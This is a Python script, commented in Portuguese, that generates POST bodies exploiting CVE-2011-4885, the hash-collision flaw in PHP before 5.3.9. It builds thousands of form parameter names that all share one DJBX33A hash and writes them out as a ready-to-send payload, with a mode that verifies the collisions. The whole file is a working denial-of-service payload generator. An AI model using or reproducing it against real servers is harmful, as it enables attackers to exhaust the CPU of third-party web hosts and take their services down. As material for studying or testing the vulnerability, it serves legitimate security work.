#!/usr/bin/env python3
"""Gera corpos POST com nomes de parâmetros que colidem no hash do PHP 5.3.

CVE-2011-4885: o PHP anterior a 5.3.9 calcula o hash de variáveis de entrada
com DJBX33A sem randomização. Os cinco tokens abaixo têm o mesmo hash de 32
bits; concatenar sete deles produz 5^7 = 78.125 nomes distintos que caem no
mesmo balde da tabela hash. Inserir K nomes no mesmo balde custa O(K^2).

O corpo é `nome1=&nome2=&...&nomeK=&`, no formato
application/x-www-form-urlencoded. Os bytes 0x17 e 0x9b fazem parte dos
tokens e são enviados crus, como no PoC público de Krzysztof Kotowicz.

Uso:
    python gen_payload.py --k 16000 --output /tmp/payload.bin
    python gen_payload.py --k 16000 --check
"""
from __future__ import annotations

import argparse
import itertools
from pathlib import Path

# Tokens com o mesmo hash DJBX33A de 32 bits no PHP 5.3.
TOKENS: tuple[bytes, ...] = (
    b"Ez",
    b"FY",
    b"G8",
    b"H\x17",
    b"D\x9b",
)
MASK64 = (1 << 64) - 1
MASK32 = (1 << 32) - 1


def php53_hash(key: bytes) -> int:
    """Hash DJBX33A usado pelo PHP 5.3 (zend_inline_hash_func)."""
    h = 5381
    for byte in key:
        h = ((h << 5) + h + byte) & MASK64
    return h


def colliding_keys(count: int, length: int = 7):
    """Gera `count` chaves distintas, todas com o mesmo hash."""
    total = len(TOKENS) ** length
    if count < 1:
        raise ValueError("count deve ser positivo")
    if count > total:
        raise ValueError(f"count={count} excede o total disponível ({total})")
    for combination in itertools.islice(
        itertools.product(TOKENS, repeat=length), count
    ):
        yield b"".join(combination)


def build_body(count: int, length: int = 7) -> bytes:
    """Monta o corpo urlencoded com `count` parâmetros colidentes."""
    return b"=&".join(colliding_keys(count, length)) + b"=&"


def check(count: int) -> None:
    hashes = {php53_hash(key) for key in colliding_keys(count)}
    if len(hashes) != 1:
        raise SystemExit(f"FALHA: {len(hashes)} hashes distintos para {count} chaves")
    value = hashes.pop()
    print(
        f"OK: {count} chaves distintas, hash único "
        f"0x{value & 0xFFFFFFFF:08x} (32 bits) / 0x{value:016x} (64 bits)"
    )


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--k", type=int, required=True, help="número de parâmetros")
    parser.add_argument("--length", type=int, default=7, help="tokens por chave")
    parser.add_argument("--output", type=Path, help="arquivo de saída")
    parser.add_argument("--check", action="store_true", help="só valida os hashes")
    args = parser.parse_args()

    if args.check:
        check(args.k)
        return

    body = build_body(args.k, args.length)
    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_bytes(body)
        print(f"{args.output}: {len(body)} bytes, {args.k} parâmetros")
    else:
        print(f"{len(body)} bytes, {args.k} parâmetros")


if __name__ == "__main__":
    main()
